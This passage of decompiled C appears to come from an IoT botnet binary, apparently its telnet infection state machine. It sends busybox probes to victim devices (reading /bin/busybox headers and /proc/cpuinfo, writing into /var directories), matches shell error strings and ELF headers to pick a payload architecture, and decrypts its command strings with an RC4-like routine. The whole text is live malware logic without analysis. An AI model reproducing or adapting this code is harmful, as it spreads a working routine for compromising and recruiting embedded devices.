                                                        (uint)(byte)(cVar74 + bVar50)) +
                                         (uint)*(byte *)((int)&local_278 + iVar33) & 0xff)) ^ uVar98
                      ;
                      uVar97 = uVar75 & 0xff;
                      *pbVar100 = *pbVar100 ^ (byte)(uVar97 >> 4) ^
                                  ((byte)(uVar75 << 3) | (byte)(uVar97 >> 5));
                      puVar28 = (uint *)0xd800a4;
                      pbVar100 = pbVar100 + 1;
                      uVar97 = uVar98;
                    } while (uVar102 != 0);
                  }
                  *(char *)((int)puVar94 + 0x186) = '\x01';
                  local_19bc = (uint *)((int)local_19b0 + 1);
                  if ((uint *)((int)local_19b0 + 1) != (uint *)0x0) {
                    local_19bc = local_19b0;
                  }
                  if (0 < (int)local_19bc) {
                    FUN_00069918(&local_1278,0,0x1000);
                    local_278 = CONCAT44(local_278._4_4_,*puVar62);
                    iVar32 = FUN_00064880(&local_278,auStack_1988);
                    if (iVar32 == 0) {
                      auStack_1988[0] = 0x3f;
                    }
                    if ((ushort)*puVar42 == 0) {
                      FUN_00064a14(*puVar52,
                                   "od -An -tx1 -N24 /bin/busybox 2>/dev/null||od -An -tx1 -N24 /bin/sh 2>/dev/null||hexdump -C -n24 /bin/busybox 2>/dev/null;echo A\'\'H_DONE\r\n"
                                   ,0x8a);
                      uVar102 = 9;
                    }
                    else {
                      iVar32 = 0;
                      do {
                        FUN_00069918(uVar89,0,0xffe);
                        puVar88 = (&PTR_s__var__00016674)[iVar32];
                        local_1278 = CONCAT62(local_1278._2_6_,0x3e);
                        FUN_00069a20(&local_1278,puVar88);
                        iVar33 = FUN_0006a0a8();
                        *(undefined8 *)((int)&local_1278 + iVar33) = uVar10;
                        *(undefined8 *)(local_1270 + iVar33) = uVar11;
                        *(undefined1 *)((int)&local_1268 + iVar33) = 0;
                        FUN_00069a20(&local_1278,puVar88);
                        iVar33 = FUN_0006a0a8();
                        *(undefined4 *)((int)&local_1278 + iVar33) = 0x2620662e;
                        builtin_strncpy(local_1270 + iVar33 + -5,"&& ",4);
                        FUN_00069a20(&local_1278,puVar88);
                        iVar33 = FUN_0006a0a8();
                        (local_1270 + iVar33)[0] = ' ';
                        (local_1270 + iVar33)[1] = '\0';
                        *(undefined8 *)((int)&local_1278 + iVar33) = uVar9;
                        FUN_00069a20(&local_1278,puVar88);
                        iVar33 = FUN_0006a0a8();
                        puVar28 = DAT_0009224c;
                        *(undefined2 *)((int)&local_1278 + iVar33) = 0x203b;
                        local_1270[iVar33 + -6] = '\0';
                        if (iVar32 == 0xb) {
                          if (*(char *)((int)DAT_0009224c + 0x17e) != '\0') {
                            FUN_0003b4d0(&local_278);
                            pbVar100 = (byte *)puVar28[0x5e];
                            uVar102 = (uint)(ushort)puVar28[0x5f];
                            FUN_00037950(abStack_168,&local_278,0x100);
                            if (uVar102 != 0) {
                              iVar33 = 0;
                              bVar50 = 0;
                              cVar74 = '\0';
                              uVar97 = 1;
                              do {
                                uVar98 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                                iVar33 = (iVar33 + 1) % 0x100;
                                bVar2 = abStack_168[iVar33];
                                bVar50 = bVar2 + bVar50;
                                sVar1 = (short)iVar33 + (ushort)bVar50;
                                sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) &
                                                0xff00);
                                bVar5 = abStack_168[sVar1];
                                abStack_168[iVar33] = abStack_168[bVar50];
                                cVar74 = bVar5 + cVar74;
                                abStack_168[bVar50] = bVar2;
                                if (-1 < (int)uVar97) {
                                  uVar98 = uVar97 >> 0x1f | uVar97 << 1;
                                }
                                uVar102 = uVar102 - 1;
                                uVar75 = abStack_168
                                         [(uint)abStack_168[(byte)(cVar74 + bVar50)] +
                                          (uint)abStack_168[sVar1] & 0xff] ^ uVar98;
                                uVar97 = uVar75 & 0xff;
                                *pbVar100 = *pbVar100 ^ (byte)(uVar97 >> 4) ^
                                            ((byte)(uVar75 << 3) | (byte)(uVar97 >> 5));
                                pbVar100 = pbVar100 + 1;
                                uVar97 = uVar98;
                              } while (uVar102 != 0);
                            }
                            *(char *)((int)puVar28 + 0x17e) = '\0';
                          }
                          FUN_00069a20(&local_1278,puVar28[0x5e]);
                          if (*(char *)((int)puVar28 + 0x17e) == '\0') {
                            FUN_0003b4d0(&local_278);
                            pbVar100 = (byte *)puVar28[0x5e];
                            uVar102 = (uint)(ushort)puVar28[0x5f];
                            FUN_00037950(abStack_168,&local_278,0x100);
                            if (uVar102 != 0) {
                              iVar33 = 0;
                              uVar98 = 0;
                              iVar34 = 0;
                              uVar97 = 1;
                              do {
                                iVar33 = (iVar33 + 1) % 0x100;
                                bVar50 = abStack_168[iVar33];
                                uVar98 = bVar50 + uVar98;
                                sVar1 = (short)iVar33 + ((ushort)uVar98 & 0xff);
                                sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) &
                                                0xff00);
                                bVar2 = abStack_168[sVar1];
                                abStack_168[iVar33] = abStack_168[uVar98 & 0xff];
                                iVar34 = (uint)bVar2 + iVar34;
                                abStack_168[uVar98 & 0xff] = bVar50;
                                uVar75 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                                if (-1 < (int)uVar97) {
                                  uVar75 = uVar97 >> 0x1f | uVar97 << 1;
                                }
                                uVar102 = uVar102 - 1;
                                uVar78 = abStack_168
                                         [(uint)abStack_168[iVar34 + uVar98 & 0xff] +
                                          (uint)abStack_168[sVar1] & 0xff] ^ uVar75;
                                uVar97 = uVar78 & 0xff;
                                *pbVar100 = *pbVar100 ^ (byte)(uVar97 >> 4) ^
                                            ((byte)(uVar78 << 3) | (byte)(uVar97 >> 5));
                                pbVar100 = pbVar100 + 1;
                                uVar97 = uVar75;
                              } while (uVar102 != 0);
                            }
                            *(char *)((int)puVar28 + 0x17e) = '\x01';
                          }
                        }
                        uVar102 = *puVar52;
                        uVar72 = FUN_0006a0a8(&local_1278);
                        FUN_00064a14(uVar102,&local_1278,uVar72);
                        FUN_00064a14(*puVar52,"\r\n",2);
                        iVar32 = iVar32 + 1;
                      } while (iVar32 != 0xc);
                      uVar102 = 7;
                    }
                    *puVar76 = uVar102;
                    puVar28 = puVar76;
joined_r0x00053d40:
                    if (0 < (int)local_19bc) break;
                  }
                  goto LAB_00055804;
                case 7:
                  puVar46 = DAT_0009224c + 0x5f;
                  puVar91 = puVar76;
                  if (*(char *)((int)DAT_0009224c + 0x186) != '\0') {
                    FUN_0003b4d0(&local_1278);
                    uVar102 = (uint)(ushort)puVar94[0x61];
                    pbVar100 = (byte *)puVar94[0x60];
                    FUN_00037950(&local_278,&local_1278,0x100);
                    if (uVar102 != 0) {
                      iVar32 = 0;
                      uVar98 = 0;
                      iVar33 = 0;
                      uVar97 = 1;
                      do {
                        uVar75 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                        iVar32 = (iVar32 + 1) % 0x100;
                        bVar50 = *(byte *)((int)&local_278 + iVar32);
                        uVar98 = bVar50 + uVar98;
                        sVar1 = (short)iVar32 + ((ushort)uVar98 & 0xff);
                        iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff)
                                                      & 0xff00));
                        bVar2 = *(byte *)((int)&local_278 + iVar34);
                        *(undefined1 *)((int)&local_278 + iVar32) =
                             *(undefined1 *)((int)&local_278 + (uVar98 & 0xff));
                        iVar33 = (uint)bVar2 + iVar33;
                        *(byte *)((int)&local_278 + (uVar98 & 0xff)) = bVar50;
                        if (-1 < (int)uVar97) {
                          uVar75 = uVar97 >> 0x1f | uVar97 << 1;
                        }
                        uVar102 = uVar102 - 1;
                        uVar78 = *(byte *)((int)&local_278 +
                                          ((uint)*(byte *)((int)&local_278 +
                                                          (iVar33 + uVar98 & 0xff)) +
                                           (uint)*(byte *)((int)&local_278 + iVar34) & 0xff)) ^
                                 uVar75;
                        uVar97 = uVar78 & 0xff;
                        puVar91 = (uint *)((uint)*pbVar100 ^ uVar97 >> 4 ^
                                          (uVar78 << 3 | uVar97 >> 5));
                        *pbVar100 = (byte)puVar91;
                        pbVar100 = pbVar100 + 1;
                        uVar97 = uVar75;
                      } while (uVar102 != 0);
                    }
                    puVar28 = (uint *)*puVar90;
                    *(char *)((int)puVar94 + 0x186) = '\0';
                  }
                  pbVar100 = (byte *)puVar94[0x60];
                  local_19bc = (uint *)FUN_0006a0a8(pbVar100);
                  if (local_19bc <= puVar28) {
                    uVar97 = (int)puVar28 - (int)local_19bc;
                    uVar102 = 0;
                    pcVar71 = pcVar70;
                    do {
                      puVar86 = (uint *)0x0;
                      if (local_19bc != (uint *)0x0) {
                        while( true ) {
                          puVar28 = (uint *)(uint)pbVar100[(int)puVar86];
                          if (puVar28 != (uint *)0x3f) {
                            puVar91 = (uint *)(uint)(byte)pcVar71[(int)puVar86];
                          }
                          if (puVar28 != (uint *)0x3f && puVar91 != puVar28) break;
                          puVar86 = (uint *)((int)puVar86 + 1);
                          if (local_19bc == puVar86) goto LAB_00052200;
                        }
                      }
                      if (puVar86 == local_19bc) {
LAB_00052200:
                        local_19bc = (uint *)(uVar102 + (int)local_19bc);
                        goto LAB_00052204;
                      }
                      uVar102 = uVar102 + 1;
                      pcVar71 = pcVar71 + 1;
                    } while (uVar102 <= uVar97);
                  }
                  local_19bc = (uint *)0xffffffff;
LAB_00052204:
                  FUN_0003b4d0(&local_1278);
                  uVar102 = (uint)(ushort)puVar94[0x61];
                  FUN_00037950(&local_278,&local_1278,0x100);
                  if (uVar102 != 0) {
                    iVar32 = 0;
                    bVar50 = 0;
                    cVar74 = '\0';
                    uVar97 = 1;
                    do {
                      iVar32 = (iVar32 + 1) % 0x100;
                      cVar3 = *(char *)((int)&local_278 + iVar32);
                      bVar50 = cVar3 + bVar50;
                      sVar1 = (short)iVar32 + (ushort)bVar50;
                      iVar33 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) &
                                                    0xff00));
                      cVar4 = *(char *)((int)&local_278 + iVar33);
                      *(undefined1 *)((int)&local_278 + iVar32) =
                           *(undefined1 *)((int)&local_278 + (uint)bVar50);
                      cVar74 = cVar4 + cVar74;
                      *(char *)((int)&local_278 + (uint)bVar50) = cVar3;
                      uVar98 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                      if (-1 < (int)uVar97) {
                        uVar98 = uVar97 >> 0x1f | uVar97 << 1;
                      }
                      uVar102 = uVar102 - 1;
                      uVar75 = *(byte *)((int)&local_278 +
                                        ((uint)*(byte *)((int)&local_278 +
                                                        (uint)(byte)(cVar74 + bVar50)) +
                                         (uint)*(byte *)((int)&local_278 + iVar33) & 0xff)) ^ uVar98
                      ;
                      uVar97 = uVar75 & 0xff;
                      *pbVar100 = *pbVar100 ^ (byte)(uVar97 >> 4) ^
                                  ((byte)(uVar75 << 3) | (byte)(uVar97 >> 5));
                      puVar28 = (uint *)0xd800a4;
                      pbVar100 = pbVar100 + 1;
                      uVar97 = uVar98;
                    } while (uVar102 != 0);
                  }
                  *(char *)((int)puVar94 + 0x186) = '\x01';
                  if ((int)local_19bc < 1) goto LAB_00055804;
                  *puVar76 = 0xb;
                  if ((ushort)*puVar42 == 0x28) {
                    FUN_00064a14(*puVar52,"/bin/busybox cat /proc/cpuinfo || cat /proc/cpuinfo",0x33
                                );
                    FUN_00064a14(*puVar52,"\r\n",2);
                    *puVar76 = 10;
                  }
                  else {
                    if (*(char *)((int)puVar94 + 0x17e) != '\0') {
                      FUN_0003b4d0(&local_1278);
                      pbVar100 = (byte *)puVar94[0x5e];
                      uVar102 = (uint)(ushort)*puVar46;
                      FUN_00037950(&local_278,&local_1278,0x100);
                      if (uVar102 != 0) {
                        iVar32 = 0;
                        uVar98 = 0;
                        iVar33 = 0;
                        uVar97 = 1;
                        do {
                          uVar75 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                          iVar32 = (iVar32 + 1) % 0x100;
                          bVar50 = *(byte *)((int)&local_278 + iVar32);
                          uVar98 = bVar50 + uVar98;
                          sVar1 = (short)iVar32 + ((ushort)uVar98 & 0xff);
                          iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff
                                                                 ) & 0xff00));
                          bVar2 = *(byte *)((int)&local_278 + iVar34);
                          *(undefined1 *)((int)&local_278 + iVar32) =
                               *(undefined1 *)((int)&local_278 + (uVar98 & 0xff));
                          iVar33 = (uint)bVar2 + iVar33;
                          *(byte *)((int)&local_278 + (uVar98 & 0xff)) = bVar50;
                          if (-1 < (int)uVar97) {
                            uVar75 = uVar97 >> 0x1f | uVar97 << 1;
                          }
                          uVar102 = uVar102 - 1;
                          uVar78 = *(byte *)((int)&local_278 +
                                            ((uint)*(byte *)((int)&local_278 +
                                                            (iVar33 + uVar98 & 0xff)) +
                                             (uint)*(byte *)((int)&local_278 + iVar34) & 0xff)) ^
                                   uVar75;
                          uVar97 = uVar78 & 0xff;
                          *pbVar100 = *pbVar100 ^ (byte)(uVar97 >> 4) ^
                                      ((byte)(uVar78 << 3) | (byte)(uVar97 >> 5));
                          pbVar100 = pbVar100 + 1;
                          uVar97 = uVar75;
                        } while (uVar102 != 0);
                      }
                      *(char *)((int)puVar94 + 0x17e) = '\0';
                    }
                    uVar102 = puVar94[0x5e];
                    uVar97 = *puVar52;
                    uVar72 = FUN_0006a0a8(uVar102);
                    FUN_00064a14(uVar97,uVar102,uVar72);
                    FUN_00064a14(*puVar52,"\r\n",2);
                    puVar28 = DAT_0009224c;
                    if (*(char *)((int)DAT_0009224c + 0x17e) == '\0') {
                      FUN_0003b4d0(&local_1278);
                      pbVar100 = (byte *)puVar28[0x5e];
                      uVar102 = (uint)(ushort)puVar28[0x5f];
                      FUN_00037950(&local_278,&local_1278,0x100);
                      if (uVar102 != 0) {
                        iVar32 = 0;
                        bVar50 = 0;
                        cVar74 = '\0';
                        uVar97 = 1;
                        do {
                          uVar98 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                          iVar32 = (iVar32 + 1) % 0x100;
                          cVar3 = *(char *)((int)&local_278 + iVar32);
                          bVar50 = cVar3 + bVar50;
                          sVar1 = (short)iVar32 + (ushort)bVar50;
                          iVar33 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff
                                                                 ) & 0xff00));
                          cVar4 = *(char *)((int)&local_278 + iVar33);
                          *(undefined1 *)((int)&local_278 + iVar32) =
                               *(undefined1 *)((int)&local_278 + (uint)bVar50);
                          cVar74 = cVar4 + cVar74;
                          *(char *)((int)&local_278 + (uint)bVar50) = cVar3;
                          if (-1 < (int)uVar97) {
                            uVar98 = uVar97 >> 0x1f | uVar97 << 1;
                          }
                          uVar102 = uVar102 - 1;
                          uVar75 = *(byte *)((int)&local_278 +
                                            ((uint)*(byte *)((int)&local_278 +
                                                            (uint)(byte)(cVar74 + bVar50)) +
                                             (uint)*(byte *)((int)&local_278 + iVar33) & 0xff)) ^
                                   uVar98;
                          uVar97 = uVar75 & 0xff;
                          *pbVar100 = *pbVar100 ^ (byte)(uVar97 >> 4) ^
                                      ((byte)(uVar75 << 3) | (byte)(uVar97 >> 5));
                          pbVar100 = pbVar100 + 1;
                          uVar97 = uVar98;
                        } while (uVar102 != 0);
                      }
                      *(char *)((int)puVar28 + 0x17e) = '\x01';
                    }
                  }
                  break;
                case 8:
                  if ((uint *)0x17 < puVar28) {
                    puVar94 = (uint *)0x0;
                    do {
                      pcVar71 = pcVar93 + (int)puVar94;
                      if (pcVar71[0x1c] == 'o') {
                        cVar74 = pcVar71[0x1d];
                        bVar104 = cVar74 == ' ';
                        if (bVar104) {
                          cVar74 = pcVar71[0x1e];
                        }
                        if (bVar104 && cVar74 == 's') {
                          cVar74 = pcVar71[0x1f];
                          bVar104 = cVar74 == 'u';
                          if (bVar104) {
                            cVar74 = pcVar71[0x20];
                          }
                          if (bVar104 && cVar74 == 'c') {
                            cVar74 = pcVar71[0x21];
                            bVar104 = cVar74 == 'h';
                            if (bVar104) {
                              cVar74 = pcVar71[0x22];
                            }
                            if (bVar104 && cVar74 == ' ') {
                              cVar74 = pcVar71[0x23];
                              bVar104 = cVar74 == 'f';
                              if (bVar104) {
                                cVar74 = pcVar71[0x24];
                              }
                              if (bVar104 && cVar74 == 'i') {
                                cVar74 = pcVar71[0x25];
                                bVar104 = cVar74 == 'l';
                                if (bVar104) {
                                  cVar74 = pcVar71[0x26];
                                }
                                if (bVar104 && cVar74 == 'e') {
                                  cVar74 = pcVar71[0x27];
                                  bVar104 = cVar74 == ' ';
                                  if (bVar104) {
                                    cVar74 = pcVar71[0x28];
                                  }
                                  if (bVar104 && cVar74 == 'o') {
                                    cVar74 = pcVar71[0x29];
                                    bVar104 = cVar74 == 'r';
                                    if (bVar104) {
                                      cVar74 = pcVar71[0x2a];
                                    }
                                    if (bVar104 && cVar74 == ' ') {
                                      cVar74 = pcVar71[0x2b];
                                      bVar104 = cVar74 == 'd';
                                      if (bVar104) {
                                        cVar74 = pcVar71[0x2c];
                                      }
                                      if (bVar104 && cVar74 == 'i') {
                                        cVar74 = pcVar71[0x2d];
                                        bVar104 = cVar74 == 'r';
                                        if (bVar104) {
                                          cVar74 = pcVar71[0x2e];
                                        }
                                        if (bVar104 && cVar74 == 'e') {
                                          cVar74 = pcVar71[0x2f];
                                          bVar104 = cVar74 == 'c';
                                          if (bVar104) {
                                            cVar74 = pcVar71[0x30];
                                          }
                                          if (bVar104 && cVar74 == 't') {
                                            cVar74 = pcVar71[0x31];
                                            bVar104 = cVar74 == 'o';
                                            if (bVar104) {
                                              cVar74 = pcVar71[0x32];
                                            }
                                            if ((bVar104 && cVar74 == 'r') && (pcVar71[0x33] == 'y')
                                               ) {
                                              if (puVar94 != (uint *)0xffffffe7) goto LAB_00055f58;
                                              break;
                                            }
                                          }
                                        }
                                      }
                                    }
                                  }
                                }
                              }
                            }
                          }
                        }
                      }
                      puVar94 = (uint *)((int)puVar94 + 1);
                    } while (puVar94 <= puVar28 + -6);
                  }
                  if ((uint *)0x10 < puVar28) {
                    pcVar71 = (char *)0x0;
                    do {
                      pcVar80 = pcVar93 + (int)pcVar71;
                      cVar74 = pcVar80[0x1c];
                      bVar104 = cVar74 == 'c';
                      if (bVar104) {
                        cVar74 = pcVar80[0x1d];
                      }
                      if (bVar104 && cVar74 == 'o') {
                        cVar74 = pcVar80[0x1e];
                        bVar104 = cVar74 == 'm';
                        if (bVar104) {
                          cVar74 = pcVar80[0x1f];
                        }
                        if (bVar104 && cVar74 == 'm') {
                          cVar74 = pcVar80[0x20];
                          bVar104 = cVar74 == 'a';
                          if (bVar104) {
                            cVar74 = pcVar80[0x21];
                          }
                          if (bVar104 && cVar74 == 'n') {
                            cVar74 = pcVar80[0x22];
                            bVar104 = cVar74 == 'd';
                            if (bVar104) {
                              cVar74 = pcVar80[0x23];
                            }
                            if (bVar104 && cVar74 == ' ') {
                              cVar74 = pcVar80[0x24];
                              bVar104 = cVar74 == 'n';
                              if (bVar104) {
                                cVar74 = pcVar80[0x25];
                              }
                              if (bVar104 && cVar74 == 'o') {
                                cVar74 = pcVar80[0x26];
                                bVar104 = cVar74 == 't';
                                if (bVar104) {
                                  cVar74 = pcVar80[0x27];
                                }
                                if (bVar104 && cVar74 == ' ') {
                                  cVar74 = pcVar80[0x28];
                                  bVar104 = cVar74 == 'f';
                                  if (bVar104) {
                                    cVar74 = pcVar80[0x29];
                                  }
                                  if (bVar104 && cVar74 == 'o') {
                                    cVar74 = pcVar80[0x2a];
                                    bVar104 = cVar74 == 'u';
                                    if (bVar104) {
                                      cVar74 = pcVar80[0x2b];
                                    }
                                    if ((bVar104 && cVar74 == 'n') && (pcVar80[0x2c] == 'd')) {
                                      if (pcVar71 != (char *)0xffffffee) goto LAB_00055f58;
                                      break;
                                    }
                                  }
                                }
                              }
                            }
                          }
                        }
                      }
                      pcVar71 = pcVar71 + 1;
                    } while (pcVar71 <= (char *)((int)puVar28 + -0x11));
                  }
                  if ((uint *)0xf < puVar28) {
                    puVar94 = (uint *)0x0;
                    do {
                      pcVar71 = pcVar93 + (int)puVar94;
                      if (pcVar71[0x1c] == 'a') {
                        cVar74 = pcVar71[0x1d];
                        bVar104 = cVar74 == 'p';
                        if (bVar104) {
                          cVar74 = pcVar71[0x1e];
                        }
                        if (bVar104 && cVar74 == 'p') {
                          cVar74 = pcVar71[0x1f];
                          bVar104 = cVar74 == 'l';
                          if (bVar104) {
                            cVar74 = pcVar71[0x20];
                          }
                          if (bVar104 && cVar74 == 'e') {
                            cVar74 = pcVar71[0x21];
                            bVar104 = cVar74 == 't';
                            if (bVar104) {
                              cVar74 = pcVar71[0x22];
                            }
                            if (bVar104 && cVar74 == ' ') {
                              cVar74 = pcVar71[0x23];
                              bVar104 = cVar74 == 'n';
                              if (bVar104) {
                                cVar74 = pcVar71[0x24];
                              }
                              if (bVar104 && cVar74 == 'o') {
                                cVar74 = pcVar71[0x25];
                                bVar104 = cVar74 == 't';
                                if (bVar104) {
                                  cVar74 = pcVar71[0x26];
                                }
                                if (bVar104 && cVar74 == ' ') {
                                  cVar74 = pcVar71[0x27];
                                  bVar104 = cVar74 == 'f';
                                  if (bVar104) {
                                    cVar74 = pcVar71[0x28];
                                  }
                                  if (bVar104 && cVar74 == 'o') {
                                    cVar74 = pcVar71[0x29];
                                    bVar104 = cVar74 == 'u';
                                    if (bVar104) {
                                      cVar74 = pcVar71[0x2a];
                                    }
                                    if ((bVar104 && cVar74 == 'n') && (pcVar71[0x2b] == 'd')) {
                                      if (puVar94 != (uint *)0xffffffef) goto LAB_00055f58;
                                      break;
                                    }
                                  }
                                }
                              }
                            }
                          }
                        }
                      }
                      puVar94 = (uint *)((int)puVar94 + 1);
                    } while (puVar94 <= puVar28 + -4);
                  }
                  if ((uint *)0xc < puVar28) {
                    pcVar71 = (char *)0x0;
                    do {
                      pcVar80 = pcVar93 + (int)pcVar71;
                      cVar74 = pcVar80[0x1c];
                      bVar104 = cVar74 == 'N';
                      if (bVar104) {
                        cVar74 = pcVar80[0x1d];
                      }
                      if (bVar104 && cVar74 == 'o') {
                        cVar74 = pcVar80[0x1e];
                        bVar104 = cVar74 == ' ';
                        if (bVar104) {
                          cVar74 = pcVar80[0x1f];
                        }
                        if (bVar104 && cVar74 == 's') {
                          cVar74 = pcVar80[0x20];
                          bVar104 = cVar74 == 'u';
                          if (bVar104) {
                            cVar74 = pcVar80[0x21];
                          }
                          if (bVar104 && cVar74 == 'c') {
                            cVar74 = pcVar80[0x22];
                            bVar104 = cVar74 == 'h';
                            if (bVar104) {
                              cVar74 = pcVar80[0x23];
                            }
                            if (bVar104 && cVar74 == ' ') {
                              cVar74 = pcVar80[0x24];
                              bVar104 = cVar74 == 'f';
                              if (bVar104) {
                                cVar74 = pcVar80[0x25];
                              }
                              if (bVar104 && cVar74 == 'i') {
                                cVar74 = pcVar80[0x26];
                                bVar104 = cVar74 == 'l';
                                if (bVar104) {
                                  cVar74 = pcVar80[0x27];
                                }
                                if ((bVar104 && cVar74 == 'e') && (pcVar80[0x28] == '\0')) {
                                  if (pcVar71 != (char *)0xfffffff2) goto LAB_00055f58;
                                  break;
                                }
                              }
                            }
                          }
                        }
                      }
                      pcVar71 = pcVar71 + 1;
                    } while (pcVar71 <= (char *)((int)puVar28 + -0xd));
                  }
                  if (puVar28 < (uint *)0x3) goto LAB_00055804;
                  pcVar71 = (char *)0x0;
                  while( true ) {
                    pcVar80 = pcVar93 + (int)pcVar71;
                    cVar74 = pcVar80[0x1c];
                    bVar104 = cVar74 == 'E';
                    if (bVar104) {
                      cVar74 = pcVar80[0x1d];
                    }
                    if ((bVar104 && cVar74 == 'L') && (pcVar80[0x1e] == 'F')) break;
                    pcVar71 = pcVar71 + 1;
                    if ((char *)((int)puVar28 + -3) < pcVar71) goto LAB_00055804;
                  }
                  local_19bc = (uint *)(pcVar71 + 3);
                  if (((int)local_19bc < 1) || ((int)puVar28 < (int)(pcVar71 + 0x16)))
                  goto LAB_00055804;
                  pcVar71 = (char *)((int)puVar96 + (int)pcVar71);
                  uVar22 = *(ushort *)(pcVar71 + 0x30);
                  *(ushort *)puVar42 = uVar22;
                  cVar74 = pcVar71[0x23];
                  *(char *)((int)puVar96 + 0x41e) = cVar74;
                  cVar3 = pcVar71[0x22];
                  if (cVar74 == '\x02') {
                    uVar22 = uVar22 << 8 | uVar22 >> 8;
                    *(ushort *)puVar42 = uVar22;
                  }
                  *(char *)((int)puVar96 + 0x41f) = cVar3;
                  if (((uVar22 == 0) || (uVar22 == 3 || cVar74 == '\0')) || (cVar3 == '\0')) {
                    if (-1 < (int)*puVar52) {
                      FUN_0006b6d4();
                    }
                    if (*puVar65 < 3) {
                      iVar32 = (&DAT_00091e08)[*puVar65 * 9];
                      if (0 < iVar32) {
                        (&DAT_00091e08)[*puVar65 * 9] = iVar32 + -1;
                      }
                    }
                    *puVar59 = 0;
                    *puVar65 = 0xffffffff;
                    *puVar58 = 0;
                    if (*puVar57 != 0) {
                      thunk_FUN_000623e0();
                      *puVar57 = 0;
                      *puVar56 = 0;
                      *puVar79 = 0;
                    }
                    if (*puVar61 != 0) {
                      thunk_FUN_000623e0();
                      *puVar61 = 0;
                      *pbVar55 = 0;
                    }
                    *puVar76 = 0;
                    *puVar52 = 0xffffffff;
                    puVar28 = puVar76;
                    goto LAB_0004f918;
                  }
                  if (-1 < (int)*puVar52) {
                    FUN_0006b6d4();
                  }
                  if (*puVar65 < 3) {
                    iVar32 = (&DAT_00091e08)[*puVar65 * 9];
                    if (0 < iVar32) {
                      (&DAT_00091e08)[*puVar65 * 9] = iVar32 + -1;
                    }
                  }
                  *puVar59 = 0;
                  *puVar65 = 0xffffffff;
                  *puVar58 = 0;
                  if (*puVar57 != 0) {
                    thunk_FUN_000623e0();
                    *puVar57 = 0;
                    *puVar56 = 0;
                    *puVar79 = 0;
                  }
                  *puVar52 = 0xffffffff;
                  *puVar76 = 0;
                  local_1270[0] = '\0';
                  local_126c = 0;
                  if (*puVar52 != 0xffffffff) {
                    FUN_0006b6d4();
                  }
                  uVar102 = FUN_00064b78(2,1,0);
                  *puVar52 = uVar102;
                  uVar19 = DAT_000511a8;
                  uVar107 = DAT_000511a0;
                  if (uVar102 != 0xffffffff) {
                    *puVar90 = 0;
                    *puVar57 = 0;
                    *puVar59 = 0;
                    *puVar58 = 0;
                    *puVar65 = 0xffffffff;
                    *(char *)puVar43 = '\0';
                    *(undefined8 *)puVar56 = uVar107;
                    *(undefined8 *)(puVar96 + 0x10c) = uVar19;
                    FUN_00069918(puVar68,0,0x400);
                    *pcVar54 = '\0';
                    uVar97 = FUN_00061e18(uVar102,3,0);
                    FUN_00061e18(uVar102,4,uVar97 | 0x800);
                    *puVar76 = 1;
                    uVar102 = *puVar52;
                    *puVar67 = DAT_000922b8;
                    local_1278._2_6_ = (uint6)(ushort)*puVar66;
                    local_1278 = CONCAT62(local_1278._2_6_,2);
                    local_1278 = CONCAT44(*puVar62,(uint)local_1278);
                    FUN_000646ac(uVar102,&local_1278);
                  }
                  FUN_0005726c(puVar52,0);
                  *pcVar60 = '\0';
                  uVar102 = *puVar52;
                  *(undefined1 *)(*puVar61 + 0x198) = 1;
                  if (-1 < (int)uVar102) {
                    FUN_0006b6d4();
                  }
                  if (*puVar65 < 3) {
                    iVar32 = (&DAT_00091e08)[*puVar65 * 9];
                    if (0 < iVar32) {
                      (&DAT_00091e08)[*puVar65 * 9] = iVar32 + -1;
                    }
                  }
                  *puVar59 = 0;
                  *puVar65 = 0xffffffff;
                  *puVar58 = 0;
                  if (*puVar57 != 0) {
                    thunk_FUN_000623e0();
                    *puVar57 = 0;
                    *puVar56 = 0;
                    *puVar79 = 0;
                  }
                  *puVar52 = 0xffffffff;
                  *puVar76 = 0;
                  local_1270[0] = '\0';
                  local_126c = 0;
                  if (*puVar52 != 0xffffffff) {
                    FUN_0006b6d4();
                  }
                  uVar102 = FUN_00064b78(2,1,0);
                  *puVar52 = uVar102;
                  uVar19 = DAT_000511a8;
                  uVar107 = DAT_000511a0;
                  if (uVar102 != 0xffffffff) {
                    *puVar90 = 0;
                    *puVar57 = 0;
                    *puVar59 = 0;
                    *puVar58 = 0;
                    *puVar65 = 0xffffffff;
                    *(char *)puVar43 = '\0';
                    *(undefined8 *)puVar56 = uVar107;
                    *(undefined8 *)(puVar96 + 0x10c) = uVar19;
                    FUN_00069918(puVar68,0,0x400);
                    *pcVar54 = '\0';
                    uVar97 = FUN_00061e18(uVar102,3,0);
                    FUN_00061e18(uVar102,4,uVar97 | 0x800);
                    *puVar76 = 1;
                    uVar102 = *puVar52;
                    *puVar67 = DAT_000922b8;
                    local_1278._2_6_ = (uint6)(ushort)*puVar66;
                    local_1278 = CONCAT62(local_1278._2_6_,2);
                    local_1278 = CONCAT44(*puVar62,(uint)local_1278);
                    FUN_000646ac(uVar102,&local_1278);
                  }
                  break;
                case 9:
                  if ((uint *)0x5 < puVar28) {
                    pcVar71 = (char *)0x0;
                    do {
                      pcVar80 = pcVar93 + (int)pcVar71;
                      if (pcVar80[0x1c] == 'H') {
                        cVar74 = pcVar80[0x1d];
                        bVar104 = cVar74 == '_';
                        if (bVar104) {
                          cVar74 = pcVar80[0x1e];
                        }
                        if (bVar104 && cVar74 == 'D') {
                          cVar74 = pcVar80[0x1f];
                          bVar104 = cVar74 == 'O';
                          if (bVar104) {
                            cVar74 = pcVar80[0x20];
                          }
                          if ((bVar104 && cVar74 == 'N') && (pcVar80[0x21] == 'E'))
                          goto code_r0x00050810;
                        }
                      }
                      pcVar71 = pcVar71 + 1;
                      if ((char *)((int)puVar28 + -6) < pcVar71) break;
